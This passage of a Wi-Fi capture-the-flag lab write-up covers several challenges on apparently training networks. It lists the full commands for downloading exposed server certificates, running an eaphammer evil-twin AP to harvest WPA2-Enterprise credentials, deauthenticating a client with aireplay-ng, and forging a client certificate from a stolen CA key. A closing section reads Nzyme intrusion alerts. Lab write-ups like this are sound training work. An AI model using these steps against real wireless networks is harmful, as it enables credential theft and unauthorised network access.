## Exploitation

Key steps:
1. We repeat the steps of challenge 22 to connect to wifi-regional.
2. We access the directory 192.168.7.1/`<HIDDEN_DIRECTORY>` through the browser.
3. We download the certificates.

Commands:

```
sudo wget -r -np -nH --cut-dirs=1 -R "index.html*" http://192.168.7.1/<HIDDEN_DIRECTORY>/
```

## Result:

Obtaining the flag:

![](images/challenge24.2.png)

Access to the server certificates:

![](images/challenge24.3.png)

Downloading the certificates:

![](images/challenge24.4.png)

---

# EAC-2-25. Flag Administrator wifi-corp

## Basic information

- **Date:** 10/10/26
- **Objective:** Obtain the administrator's flag on the website of the wifi-corp AP
- **SSID:** wifi-corp
- **BSSID:** F0:9F:C2:71:22:15
- **BSSID:** F0:9F:C2:71:22:1A
- **Channel:** 44
- **Encryption:** WPA2

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w ~/wifi/scan22 -c 44 --wps
```

## Observations:

![](images/challenge25.1.png)

---

## Exploitation

Key steps:
1. We import the certificates downloaded in the previous challenge with eaphammer.
2. We bring up the Rogue AP that will impersonate wifi-corp with eaphammer, using the certificates imported in the previous step.
3. We deauthenticate the client 64:32:A8:BA:6C:41 against the two legitimate wifi-corp APs with aireplay-ng.
4. Once we obtain the user's credentials, we prepare the wpa_supplicant .conf file to connect to the wifi-corp network. The content of the file will be the following:
```
network={
  ssid="wifi-corp"
  scan_ssid=1
  key_mgmt=WPA-EAP
  eap=PEAP
  identity="CONTOSO\Administrator"
  password="<PASSWORD>"
  phase2="auth=MSCHAPV2"
  ca_cert="/home/user/certs/ca.crt"
}
```

5. We run wpa_supplicant to connect to the wifi-corp AP.
6. From another terminal we request an IP address from the server with dhclient.
7. We access the server by entering the credentials and obtain the flag.

Commands:

```
1.
python3 ./eaphammer --cert-wizard import --server-cert /home/user/certs/server.crt --ca-cert /home/user/certs/ca.crt --private-key /home/user/certs/server.key --private-key-passwd whatever

2.
python3 ./eaphammer -i wlan4 --auth wpa-eap --essid wifi-corp --creds --negotiate balanced

3.
sudo aireplay-ng -0 0 -a F0:9F:C2:71:22:15 wlan1mon -c 64:32:A8:BA:6C:41
sudo aireplay-ng -0 0 -a F0:9F:C2:71:22:1A wlan0mon -c 64:32:A8:BA:6C:41

5.
sudo wpa_supplicant -Dnl80211 -i wlan3 -c 25.conf

6.
sudo dhclient wlan3 -v
```

## Result:

Importing the certificates downloaded in the previous challenge:

![](images/challenge25.2.png)

Obtaining the client's credentials with eaphammer:

![](images/challenge25.3.png)

Obtaining the flag:

![](images/challenge25.4.png)

---

# EAC-2-26. Flag wifi-global

## Basic information

- **Date:** 10/10/26
- **Objective:** Obtain the flag on the wifi-global AP
- **SSID:** wifi-global
- **BSSID:** F0:9F:C2:71:22:17
- **Channel:** 44
- **Encryption:** WPA2

---

## Reconnaissance

Commands used:

```
sudo airodump-ng wlan0mon -w ~/wifi/scan22 -c 44 --wps
```

## Observations:

![](images/challenge26.1.png)

---

## Exploitation

Key steps:
1. We generate our own certificates using the downloaded ones. To avoid losing the originals, it is advisable to make a copy.
2. We set up the wpa_supplicant configuration file so that it points to wifi-global and uses our certificates. The content of the file must be the following:
```
network={
	ssid="wifi-global"
	scan_ssid=1
	mode=0
	proto=RSN
	key_mgmt=WPA-EAP
	auth_alg=OPEN
	eap=TLS
	identity="GLOBAL\GlobalAdmin"
	ca_cert="./ca.crt"
	client_cert="./client.rogue.crt"
	private_key="./client.rogue.key"
	private_key_passwd="whatever"
}
```

IMPORTANT! Since relative paths are used in the wpa_supplicant configuration file, it must be run from the location of these files.

3. We run wpa_supplicant and connect to the wifi-global AP.
4. We request an IP address from the server with dhclient to obtain the address of the server itself.
5. We access the server through the web browser and find the flag.

Commands:

```
openssl genrsa -out client.rogue.key 2048

openssl req -config client.conf -new -key client.rogue.key -out client.rogue.csr

openssl x509 -days 730 -extfile client.ext -CA ca.crt -CAkey ca.key -CAserial ca.serial -in client.rogue.csr -req -out client.rogue.crt

wpa_supplicant -Dnl80211 -i wlan4 -c wps_26.conf

dhclient wlan4 -v
```

## Result:

Connection to the wifi-global AP from the rogue AP brought up with wpa_supplicant:

![](images/challenge26.2.png)

Obtaining the server IP address with dhclient:

![](images/challenge26.3.png)

---

## Tips

## Errors or blockers:

You have to be careful with the file locations, the names and the location from which the commands are run.

---

# EAC-2-27. MAC Nzyme

## Basic information

- **Date:** 10/10/26
- **Objective:** Find the MAC of the first attacker detected by Nzyme

---

## Enumeration

We access Nzyme from the local host 127.0.0.1 with the username and password admin/admin.
In the "Alerts" section we can see all the alerts detected by the software.

![](images/challenge27.2.png)

In the list we see that at the beginning many appear with "UNKNOWN_SSID". In these, it has not detected the MAC. The first one in which it detects a MAC is "UNEXPECTED_BSSID_PROBERESP".

If we open it to see the information, we can see the source and destination MAC address.

## Result:

Obtaining the MAC:

![](images/challenge27.1.png)

---
